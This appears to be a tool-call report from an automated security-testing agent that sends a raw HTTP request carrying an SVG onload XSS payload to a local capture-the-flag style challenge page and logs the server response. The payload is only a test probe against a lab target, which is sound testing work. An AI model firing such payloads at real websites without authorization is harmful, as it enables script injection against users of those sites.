# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: svg_xss_raw_packet_test
- **Call ID**: 3EL3Kq8ZZHXi4IQ9K4nllc6I0CT

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: XSS
method: GET
packet: |
    GET /page?name=%3Csvg%20onload%3Dalert(%27XSS%27)%3E HTTP/1.1
    Host: 127.0.0.1:32787
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
    Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
redirect-times: 3
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [GET] http://127.0.0.1:32787/page?name=%3Csvg%20onload%3Dalert(%27XSS%27)%3E (https=false)
[info] request packet (235 bytes):
GET /page?name=%3Csvg%20onload%3Dalert(%27XSS%27)%3E HTTP/1.1
Host: 127.0.0.1:32787
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8


[info] remote 127.0.0.1:32787 is open
[info] dns: 167ns, connect: 135.812µs, server: 156.929499ms, total: 158.366074ms
[info] response: HTTP/1.0 200 OK (body size: 918)
[info] request packet [size:235] saved to /home/djx/yakit-projects/temp/http-request-3009708148.txt
[info] response packet [size:1073] saved to /home/djx/yakit-projects/temp/http-response-1880802538.txt
[info] response packet (1073 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:52:42 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>

[info] searching keyword pattern: XSS
``````````

## STDERR

(empty)
